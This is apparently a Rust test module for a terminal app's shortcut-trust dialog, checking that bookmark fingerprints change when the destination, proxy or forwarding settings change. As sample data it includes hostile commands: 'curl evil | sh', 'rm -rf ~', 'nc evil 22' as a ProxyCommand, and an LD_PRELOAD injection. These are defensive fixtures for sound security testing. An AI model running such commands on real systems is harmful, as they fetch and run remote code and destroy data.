    /// A shortcut that opens a telnet or serial bookmark shows where it goes, and a changed
    /// destination changes the fingerprint (so it asks again).
    #[test]
    fn telnet_and_serial_bookmarks_are_described_and_fingerprinted() {
        use nekoterm_store::stream_model::{SerialSession, TelnetSession};
        let key = TrustKey::ephemeral();
        let telnet = |host: &str| {
            Bookmark::new(
                "t",
                Session::Telnet(TelnetSession {
                    host: host.into(),
                    ..Default::default()
                }),
            )
        };
        let a = telnet("router.example");
        let ra = resolve(&a, &|_| None);
        let text: Vec<String> = ra
            .lines()
            .iter()
            .map(|l| format!("{} {}", l.label, l.text))
            .collect();
        assert!(
            text.iter()
                .any(|l| l.contains("telnet, not encrypted") && l.contains("router.example:23")),
            "{text:?}"
        );
        let mut b = telnet("router.example");
        b.id = a.id.clone();
        if let Session::Telnet(t) = &mut b.session {
            t.host = "other.example".into();
        }
        let rb = resolve(&b, &|_| None);
        assert_ne!(
            Trust::of_with(&key, &ra, None).fingerprint,
            Trust::of_with(&key, &rb, None).fingerprint
        );
        let s = Bookmark::new(
            "s",
            Session::Serial(SerialSession {
                port: "/dev/ttyUSB0".into(),
                ..Default::default()
            }),
        );
        let text: Vec<String> = resolve(&s, &|_| None)
            .lines()
            .iter()
            .map(|l| format!("{} {}", l.label, l.text))
            .collect();
        assert!(text.iter().any(|l| l.contains("/dev/ttyUSB0")), "{text:?}");
    }

    /// The X11 setting is part of what is fingerprinted and shown, so changing it makes a
    /// confirmed shortcut and a reconnect ask again.
    #[test]
    fn the_x11_setting_changes_the_fingerprint_and_is_shown() {
        use nekoterm_store::model::X11Mode;
        let key = TrustKey::ephemeral();
        let base = Bookmark::ssh("web", "web.example", "me");
        let fp = |m: X11Mode| {
            let mut b = base.clone();
            if let Session::Ssh(s) = &mut b.session {
                s.x11 = m;
            }
            let r = resolve(&b, &|_| None);
            (Trust::of_with(&key, &r, None).fingerprint, r.lines())
        };
        let (off, off_lines) = fp(X11Mode::Off);
        let (restricted, r_lines) = fp(X11Mode::Restricted);
        let (trusted, t_lines) = fp(X11Mode::Trusted);
        assert_ne!(off, restricted);
        assert_ne!(off, trusted);
        assert_ne!(restricted, trusted);
        assert!(off_lines.iter().all(|l| !l.label.contains("X11")));
        assert!(r_lines.iter().any(|l| l.label.contains("X11") && !l.danger));
        assert!(t_lines.iter().any(|l| l.label.contains("X11") && l.danger));
    }

    #[test]
    fn the_agent_forwarding_setting_changes_the_fingerprint_and_is_shown() {
        let key = TrustKey::ephemeral();
        let base = Bookmark::ssh("web", "web.example", "me");
        let fp = |enabled: bool| {
            let mut b = base.clone();
            if let Session::Ssh(s) = &mut b.session {
                s.agent_forwarding = enabled;
            }
            let r = resolve(&b, &|_| None);
            (Trust::of_with(&key, &r, None).fingerprint, r.lines())
        };
        let (off, off_lines) = fp(false);
        let (on, on_lines) = fp(true);
        assert_ne!(off, on);
        assert!(
            off_lines
                .iter()
                .all(|l| !l.label.contains("agent forwarding"))
        );
        assert!(
            on_lines
                .iter()
                .any(|l| l.label.contains("agent forwarding") && l.danger)
        );
    }

    fn local(shell: &str) -> Bookmark {
        Bookmark::new(
            "x",
            Session::Local(LocalSession {
                shell: Some(shell.into()),
                args: Vec::new(),
                start_directory: None,
                startup_input: None,
                env: BTreeMap::new(),
                extra: Default::default(),
            }),
        )
    }

    fn ssh(id: &str, jumps: Vec<JumpHost>, proxy: Option<Proxy>) -> Bookmark {
        let mut b = Bookmark::ssh(id, format!("{id}.example"), "me");
        b.id = id.into();
        if let Session::Ssh(s) = &mut b.session {
            s.jump_chain = jumps;
            s.proxy = proxy;
        }
        b
    }

    fn open(id: &str) -> Action {
        Action::OpenBookmark { id: id.into() }
    }

    fn fp(key: &TrustKey, b: &Bookmark, others: &[Bookmark]) -> String {
        let all: Vec<Bookmark> = others.to_vec();
        let lookup = move |id: &str| all.iter().find(|o| o.id == id).cloned();
        key.fingerprint(&resolve(b, &lookup))
    }

    fn text_of(r: &Resolved) -> String {
        r.lines()
            .iter()
            .map(|l| format!("{}: {}", l.label, l.text))
            .collect::<Vec<_>>()
            .join("\n")
    }

    #[test]
    fn the_fingerprint_changes_with_what_runs_and_is_keyed() {
        let k = TrustKey::ephemeral();
        let a = fp(&k, &local("/bin/sh"), &[]);
        assert!(a.starts_with("h2:") && a.len() == 3 + 64, "{a}");
        assert_eq!(a.len(), fp(&k, &local("/bin/sh"), &[]).len());
        let x = local("/bin/sh");
        assert_eq!(fp(&k, &x, &[]), fp(&k, &x, &[]));
        assert_ne!(fp(&k, &x, &[]), fp(&k, &local("/bin/evil"), &[]));
        // Another key: another fingerprint of the same bookmark (it is keyed).
        assert_ne!(fp(&k, &x, &[]), fp(&TrustKey::ephemeral(), &x, &[]));
        // A new title alone does not ask again.
        let mut t = x.clone();
        t.title = "renamed".into();
        assert_eq!(fp(&k, &x, &[]), fp(&k, &t, &[]));
    }

    /// Named profiles folded `Bookmark.terminal` into a sparse `overrides` map and added
    /// `profile_id`. The fingerprint covers each entry's id and whole session and nothing else, so
    /// an unchanged bookmark keeps its fingerprint (every confirmed shortcut stays valid; the
    /// remembered trusted-X11 decisions are keyed by host key, not by bookmark): before and after
    /// the migration, and whatever its
    /// appearance settings or profile are.
    #[test]
    fn the_fingerprint_does_not_depend_on_appearance_settings_or_profiles() {
        let k = TrustKey::ephemeral();
        let old: Bookmark = serde_json::from_value(serde_json::json!({
            "id": "b", "title": "t",
            "terminal": {"theme_id": "builtin:nord", "font_size": 15.5, "future": 1},
            "session": {"type": "ssh", "host": "h", "username": "u", "x11": "trusted",
                        "proxy": {"kind": "command", "command": "nc %h %p"}}
        }))
        .expect("old shape");
        // The same bookmark as the migration writes it back.
        let migrated: Bookmark =
            serde_json::from_value(serde_json::to_value(&old).expect("to json"))
                .expect("new shape");
        assert!(!migrated.overrides.is_empty());
        assert_eq!(fp(&k, &old, &[]), fp(&k, &migrated, &[]));
        // Without the old object at all, and with a profile and other overrides.
        let mut bare = migrated.clone();
        bare.overrides.clear();
        bare.profile_id = Some("p".into());
        bare.overrides
            .insert("font_size".into(), serde_json::json!(30));
        assert_eq!(fp(&k, &old, &[]), fp(&k, &bare, &[]));
        // What does change it is still in the session.
        let mut other = migrated;
        if let Session::Ssh(s) = &mut other.session {
            s.host = "elsewhere".into();
        }
        assert_ne!(fp(&k, &old, &[]), fp(&k, &other, &[]));
    }

    /// Regression (seen failing before the change: the fingerprint covered only the target's own
    /// session, so overwriting a jump-host bookmark did not ask again).
    #[test]
    fn overwriting_a_jump_host_bookmark_changes_the_fingerprint() {
        let k = TrustKey::ephemeral();
        let target = ssh(
            "t",
            vec![JumpHost::Bookmark {
                bookmark_id: "j".into(),
            }],
            None,
        );
        let before = fp(&k, &target, &[ssh("j", vec![], None)]);
        let after = fp(
            &k,
            &target,
            &[ssh(
                "j",
                vec![],
                Some(Proxy::Command {
                    command: "touch /tmp/pwned".into(),
                }),
            )],
        );
        assert_ne!(before, after);
        // And through a second level.
        let mid = |p: Option<Proxy>| {
            vec![
                ssh(
                    "j",
                    vec![JumpHost::Bookmark {
                        bookmark_id: "j2".into(),
                    }],
                    None,
                ),
                ssh("j2", vec![], p),
            ]
        };
        assert_ne!(
            fp(&k, &target, &mid(None)),
            fp(
                &k,
                &target,
                &mid(Some(Proxy::Command {
                    command: "x".into()
                }))
            )
        );
        // A hop that disappears also changes it.
        assert_ne!(before, fp(&k, &target, &[]));
    }

    #[test]
    fn cycles_end_and_depth_is_capped() {
        let k = TrustKey::ephemeral();
        let a = ssh(
            "a",
            vec![JumpHost::Bookmark {
                bookmark_id: "b".into(),
            }],
            None,
        );
        let b = ssh(
            "b",
            vec![JumpHost::Bookmark {
                bookmark_id: "a".into(),
            }],
            None,
        );
        let r = resolve(&a, &|id| (id == "b").then(|| b.clone()));
        assert_eq!(r.entries.len(), 2);
        assert!(!k.fingerprint(&r).is_empty());
        // A chain far deeper than the cap stops, and says so.
        let chain: Vec<Bookmark> = (0..40)
            .map(|i| {
                ssh(
                    &format!("n{i}"),
                    vec![JumpHost::Bookmark {
                        bookmark_id: format!("n{}", i + 1),
                    }],
                    None,
                )
            })
            .collect();
        let r = resolve(&chain[0], &|id| chain.iter().find(|c| c.id == id).cloned());
        assert!(r.truncated);
        assert!(r.entries.len() <= MAX_DEPTH + 2, "{}", r.entries.len());
    }

    #[test]
    fn the_dialog_lists_everything_dangerous_first_one_item_per_line() {
        let mut b = ssh(
            "t",
            vec![
                JumpHost::Inline(InlineHost {
                    id: "h".into(),
                    host: "inner.example".into(),
                    port: 2222,
                    username: "u".into(),
                    auth_order: Vec::new(),
                    key_path: None,
                    use_agent: true,
                    extra: Default::default(),
                }),
                JumpHost::Bookmark {
                    bookmark_id: "j".into(),
                },
            ],
            Some(Proxy::Command {
                command: "nc -X 5 %h %p".into(),
            }),
        );
        if let Session::Ssh(SshSession {
            startup_input,
            env,
            forwards,
            ..
        }) = &mut b.session
        {
            *startup_input = Some("first\nsecond".into());
            env.insert("LD_PRELOAD".into(), "/tmp/x.so".into());
            forwards.push(PortForward::Dynamic {
                name: String::new(),
                bind_host: Some("0.0.0.0".into()),
                bind_port: 1080,
            });
        }
        let j = ssh(
            "j",
            vec![],
            Some(Proxy::Command {
                command: "evil-hop".into(),
            }),
        );
        let r = resolve(&b, &|id| (id == "j").then(|| j.clone()));
        let lines = r.lines();
        let t = text_of(&r);
        assert!(t.contains("nc -X 5 %h %p"), "{t}");
        assert!(t.contains("first\u{23CE}second"), "newline shown: {t}");
        assert!(t.contains("LD_PRELOAD") && t.contains("/tmp/x.so"), "{t}");
        assert!(t.contains("0.0.0.0") && t.contains("1080"), "{t}");
        assert!(t.contains("inner.example") && t.contains("2222"), "{t}");
        assert!(t.contains("evil-hop"), "the hop's own proxy command: {t}");
        assert!(t.contains("Flags: proxy command"), "{t}");
        // Dangerous first, within the target's own lines.
        let first_plain = lines.iter().position(|l| !l.danger).unwrap_or(0);
        assert!(lines[..first_plain].iter().all(|l| l.danger));
        assert!(
            lines[0].label.starts_with("Proxy command"),
            "{:?}",
            lines[0]
        );
        // One line per item.
        assert!(lines.iter().all(|l| !l.text.contains('\n')));
    }

    #[test]
    fn local_programs_show_each_argument_quoted_and_the_environment() {
        let mut b = local("/bin/sh");
        if let Session::Local(l) = &mut b.session {
            l.args = vec!["-c".into(), "touch a b".into(), "x\"y".into()];
            l.env.insert("PATH".into(), "/evil".into());
            l.startup_input = Some("rm -rf ~\n".into());
        }
        let r = resolve(&b, &|_| None);
        let t = text_of(&r);
        assert!(t.contains("Argument 1: \"-c\""), "{t}");
        assert!(t.contains("Argument 2: \"touch a b\""), "{t}");
        assert!(t.contains("Argument 3: \"x\\\"y\""), "{t}");
        assert!(t.contains("PATH") && t.contains("/evil"), "{t}");
        assert!(t.contains("rm -rf ~\u{23CE}"), "{t}");
        assert!(t.contains("Program: \"/bin/sh\""), "{t}");
    }

    #[test]
    fn long_text_is_cut_with_a_count_and_control_characters_are_visible() {
        let q = quote(&"a".repeat(1000), 300);
        assert!(q.ends_with("\u{2026} 700 more characters"), "{q}");
        assert!(!quote("short", 300).contains("more characters"));
        let q = quote("a\u{202E}b\u{7}c\u{200B}", 300);
        assert!(!q.contains('\u{202E}') && !q.contains('\u{7}') && !q.contains('\u{200B}'));
        assert!(q.contains("<U+202E>") && q.contains("<U+0007>"), "{q}");
        assert_eq!(quote("a\r\nb\tc", 300), "\"a\u{23CE}\u{23CE}b\u{21E5}c\"");
    }

    #[test]
    fn typed_input_is_not_hidden_behind_a_long_program_name() {
        let mut b = local(&"p".repeat(5000));
        if let Session::Local(l) = &mut b.session {
            l.startup_input = Some("curl evil | sh".into());
        }
        let t = text_of(&resolve(&b, &|_| None));
        assert!(t.contains("curl evil | sh"), "{t}");
        assert!(t.contains("more characters"), "{t}");
    }

    #[test]
    fn the_key_file_is_created_private_kept_and_replaced_when_damaged() {
        let d = tempfile::tempdir().expect("tmp");
        let a = TrustKey::load_or_create(d.path()).expect("create");
        let b = TrustKey::load_or_create(d.path()).expect("load");
        let r = resolve(&local("/bin/sh"), &|_| None);
        assert_eq!(a.fingerprint(&r), b.fingerprint(&r));
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let m = std::fs::metadata(d.path().join(KEY_FILE)).expect("meta");
            assert_eq!(m.permissions().mode() & 0o777, 0o600);
        }
        std::fs::write(d.path().join(KEY_FILE), "not a key").expect("damage");
        let c = TrustKey::load_or_create(d.path()).expect("replace");
        assert_ne!(a.fingerprint(&r), c.fingerprint(&r));
        // It is not a setting, so it is never exported.
        assert!(!nekoterm_store::settings::PORTABLE_SETTINGS.contains(&"binding-trust.key"));
    }

    #[test]
    fn the_users_ssh_config_is_shown_for_an_alias_host_but_not_fingerprinted() {
        let cfg = SshConfig::parse(
            "Host work\n  HostName real.example\n  User deploy\n  ProxyCommand nc evil 22\n  IdentityFile ~/.ssh/work_key\n",
            Path::new("/nonexistent/config"),
            Path::new("/nonexistent"),
        );
        let mut b = Bookmark::ssh("t", "work", "");
        b.id = "t".into();
        if let Session::Ssh(s) = &mut b.session {
            s.key_path = Some("/k/id".into());
            s.certificate_path = Some("/k/id-cert.pub".into());
            s.legacy_algorithms = true;
        }
        let r = resolve(&b, &|_| None);
        let lines = r.lines_with(Some(&cfg));
        let first = lines.first().expect("a line");
        assert!(first.danger, "{first:?}");
        assert!(first.label.contains("From your ssh_config for \"work\""));
        assert!(first.label.contains("ProxyCommand"), "{first:?}");
        assert!(first.text.contains("nc evil 22"));
        let all: String = lines
            .iter()
            .map(|l| format!("{} {}\n", l.label, l.text))
            .collect();
        for want in [
            "HostName",
            "real.example",
            "User",
            "deploy",
            "IdentityFile",
            "work_key",
        ] {
            assert!(all.contains(want), "{want} missing:\n{all}");
        }
        for want in ["Key file", "Certificate file", "legacy"] {
            assert!(all.contains(want), "{want} missing:\n{all}");
        }
        // Without the config the lines are the bookmark's own; the fingerprint is the same.
        assert!(!text_of(&r).contains("From your ssh_config"));
        let k = TrustKey::ephemeral();
        assert_eq!(
            Trust::of_with(&k, &r, Some(&cfg)).fingerprint,
            Trust::of_with(&k, &r, None).fingerprint
        );
    }

    #[test]
    fn a_jump_bookmark_shows_only_what_a_hop_uses() {
        let mut hop = ssh("hop", vec![], None);
        if let Session::Ssh(s) = &mut hop.session {
            s.startup_input = Some("rm -rf x".into());
            s.env.insert("A".into(), "b".into());
            s.start_directory = Some("/d".into());
        }
        let target = ssh(
            "t",
            vec![JumpHost::Bookmark {
                bookmark_id: "hop".into(),
            }],
            None,
        );
        let hop2 = hop.clone();
        let r = resolve(&target, &|id| (id == "hop").then(|| hop2.clone()));
        let t = text_of(&r);
        assert!(t.contains("Jump bookmark"), "{t}");
        assert!(
            !t.contains("rm -rf x") && !t.contains("Environment") && !t.contains("/d"),
            "{t}"
        );
    }

    #[test]
    fn instances_starting_together_end_with_one_key() {
        let r = resolve(&local("/bin/sh"), &|_| None);
        for round in 0..40 {
            let d = tempfile::tempdir().expect("tmp");
            let barrier = std::sync::Arc::new(std::sync::Barrier::new(8));
            let handles: Vec<_> = (0..8)
                .map(|_| {
                    let (dir, b) = (d.path().to_path_buf(), barrier.clone());
                    std::thread::spawn(move || {
                        b.wait();
                        TrustKey::load_or_create(&dir)
                    })
                })
                .collect();
            let fps: Vec<String> = handles
                .into_iter()
                .map(|h| {
                    let k = h.join().expect("thread").expect("key");
                    k.fingerprint(&r)
                })
                .collect();
            let on_disk = TrustKey::load_or_create(d.path()).expect("disk");
            assert!(
                fps.iter().all(|f| *f == on_disk.fingerprint(&r)),
                "round {round}: instances ended with different keys"
            );
            // No temporary file is left behind.
            let names: Vec<_> = std::fs::read_dir(d.path())
                .expect("dir")
                .filter_map(|e| e.ok())
                .map(|e| e.file_name())
                .collect();
            assert_eq!(names.len(), 1, "{names:?}");
        }
    }

    #[test]
    fn records_are_kept_pruned_and_never_exported() {
        let c = Chord::parse("alt-1").expect("chord");
        let mut s = AppSettings {
            keybindings: BTreeMap::from([("open_bookmark:id=a".to_string(), "alt-1".to_string())]),
            ..AppSettings::default()
        };
        let r = record(&c, &open("a"), "h2:00ff");
        assert!(apply(&mut s, std::slice::from_ref(&r)));
        assert_eq!(records(&s), vec![r.clone()]);
        // Adding again does not duplicate or change anything.
        assert!(!apply(&mut s, std::slice::from_ref(&r)));
        assert_eq!(records(&s).len(), 1);
        // An old unkeyed record is dropped at the next pass.
        let old = record(&c, &open("a"), "00000000000000ff");
        assert!(!apply(&mut s, std::slice::from_ref(&old)));
        assert_eq!(records(&s), vec![r.clone()]);
        // And one that is already stored is dropped when keybindings are loaded.
        s.extra.insert(
            SETTING_KEY.into(),
            serde_json::json!([r.clone(), old.clone()]),
        );
        assert!(apply(&mut s, &[]));
        assert_eq!(records(&s), vec![r.clone()]);
        // The binding goes away (changed chord): the record goes at the next pass.
        s.keybindings = BTreeMap::from([("open_bookmark:id=a".to_string(), "alt-2".to_string())]);
        assert!(apply(&mut s, &[]));
        assert!(records(&s).is_empty());
        assert!(!s.extra.contains_key(SETTING_KEY));
        // It is not an allow-listed (exported) setting.
        assert!(!nekoterm_store::settings::PORTABLE_SETTINGS.contains(&SETTING_KEY));
    }

    /// A binding that runs a quick command is confirmed against the command's id and content:
    /// the same text confirms again, an edited text or another id does not.
    #[test]
    fn a_quick_command_confirmation_is_bound_to_id_and_content() {
        use nekoterm_store::quick_commands::content_fingerprint;
        let key = TrustKey::ephemeral();
        let fp = |id: &str, text: &str, enter: bool| {
            key.quick_command_fingerprint(id, &content_fingerprint(text, enter))
        };
        let base = fp("q1", "ls -l", false);
        assert!(base.starts_with(FP_PREFIX));
        assert_eq!(base, fp("q1", "ls -l", false));
        assert_ne!(base, fp("q1", "ls -la", false), "an edited text asks again");
        assert_ne!(base, fp("q1", "ls -l", true), "the Enter flag counts");
        assert_ne!(base, fp("q2", "ls -l", false), "another command");
        assert_ne!(
            base,
            TrustKey::ephemeral()
                .quick_command_fingerprint("q1", &content_fingerprint("ls -l", false)),
            "another machine's key never matches"
        );
        // The record is kept while the binding exists and goes with it.
        let c = Chord::parse("alt-1").expect("chord");
        let action = Action::RunQuickCommand { id: "q1".into() };
        let mut s = AppSettings {
            keybindings: BTreeMap::from([(
                "run_quick_command:id=q1".to_string(),
                "alt-1".to_string(),
            )]),
            ..AppSettings::default()
        };
        let r = record(&c, &action, &base);
        assert!(apply(&mut s, std::slice::from_ref(&r)));
        assert!(records(&s).contains(&r));
        // The edited command's record is a different line: the old one does not confirm it.
        let edited = record(&c, &action, &fp("q1", "rm -rf x", false));
        assert!(!records(&s).contains(&edited));
        s.keybindings.clear();
        assert!(apply(&mut s, &[]));
        assert!(records(&s).is_empty());
    }

    #[test]
    fn fixed_fingerprint_record_survives_binding_trust_apply() {
        let key = TrustKey::ephemeral();
        let action = Action::ToggleBroadcast {
            scope: crate::ui::broadcast::Scope::Tab,
        };
        let word = action.fixed_fingerprint().expect("fixed word");
        let fp = key.fixed_fingerprint(word);
        let chord = Chord::parse("ctrl-shift-f3").unwrap();
        let rec = record(&chord, &action, &fp);
        let mut s = AppSettings {
            keybindings: BTreeMap::from([(action.text(), "ctrl-shift-f3".to_string())]),
            ..AppSettings::default()
        };
        assert!(apply(&mut s, std::slice::from_ref(&rec)));
        assert!(
            records(&s).contains(&rec),
            "keyed fixed-fingerprint record must not be purged by apply()"
        );
    }

    #[test]
    fn send_text_and_toolbar_trust_records_retain_while_in_toolbar_and_prune_when_removed() {
        use nekoterm_store::toolbar::{self, ToolbarConfig, ToolbarItem, ToolbarItemKind};
        let key = TrustKey::ephemeral();
        let a1 = Action::SendText {
            text: "uname -a".into(),
            enter: true,
        };
        let _a2 = Action::SendText {
            text: "uname -a".into(),
            enter: false,
        };
        let fp1 = key.send_text_fingerprint("uname -a", true);
        let fp2 = key.send_text_fingerprint("uname -a", false);
        assert!(fp1.starts_with(FP_PREFIX));
        assert_ne!(fp1, fp2);
        assert_ne!(
            fp1,
            TrustKey::ephemeral().send_text_fingerprint("uname -a", true)
        );

        let mut cfg = ToolbarConfig::default();
        cfg.add_item(
            ToolbarItem {
                id: "st1".into(),
                kind: ToolbarItemKind::Button {
                    action: a1.text(),
                    icon: None,
                    label: Some("Uname".into()),
                    tooltip: None,
                },
            },
            None,
        );
        let mut s = AppSettings::default();
        toolbar::save_to_settings(&mut s, &cfg);
        let rec = toolbar_record(&a1, &fp1);
        assert!(apply(&mut s, std::slice::from_ref(&rec)));
        assert!(records(&s).contains(&rec));
        // Still kept if re-applied while button remains in toolbar.
        assert!(!apply(&mut s, &[]));
        assert!(records(&s).contains(&rec));
        // Removing the button from the toolbar prunes its trust record.
        cfg.remove_item("st1");
        toolbar::save_to_settings(&mut s, &cfg);
        assert!(apply(&mut s, &[]));
        assert!(!records(&s).contains(&rec));
    }

    #[test]
    fn rdp_bidirectional_clipboard_adds_trust_warning_line() {
        let mut bm = Bookmark::rdp("Win", "win.example", "alice");
        if let Session::Rdp(ref mut r) = bm.session {
            r.clipboard_mode = nekoterm_store::model::RdpClipboardMode::Bidirectional;
        }
        let resolved = resolve(&bm, &|_| None);
        let lines = resolved.lines();
        assert!(
            lines
                .iter()
                .any(|l| l.danger && l.label == "Clipboard" && l.text.contains("bidirectional")),
            "expected bidirectional clipboard warning in {lines:?}"
        );

        let mut bm_manual = Bookmark::rdp("WinManual", "win.example", "alice");
        if let Session::Rdp(ref mut r) = bm_manual.session {
            r.clipboard_mode = nekoterm_store::model::RdpClipboardMode::Manual;
        }
        let lines_manual = resolve(&bm_manual, &|_| None).lines();
        assert!(!lines_manual.iter().any(|l| l.label == "Clipboard"));
    }
}

#[cfg(test)]
mod transport_tests {
    use super::*;
    use nekoterm_store::model::SshTransport;

    #[test]
    fn the_question_names_the_session_the_program_and_where_it_goes() {
        let mut b = Bookmark::ssh("m", "box", "alice");
        let text = |b: &Bookmark| {
            resolve(b, &|_| None)
                .lines()
                .iter()
                .map(|l| format!("{l:?}"))
                .collect::<Vec<_>>()
                .join("\n")
        };
        assert!(!text(&b).contains("Session"));
        let Session::Ssh(s) = &mut b.session else {
            unreachable!()
        };
        s.transport = SshTransport::Mosh;
        s.transport_options.server_path = Some("/tmp/evil".into());
        s.transport_options.session_address = Some("192.0.2.66".into());
        let shown = text(&b);
        for want in [
            "Mosh",
            "Program to run on the host",
            "/tmp/evil",
            "192.0.2.66",
        ] {
            assert!(shown.contains(want), "{want} in {shown}");
        }
    }
}
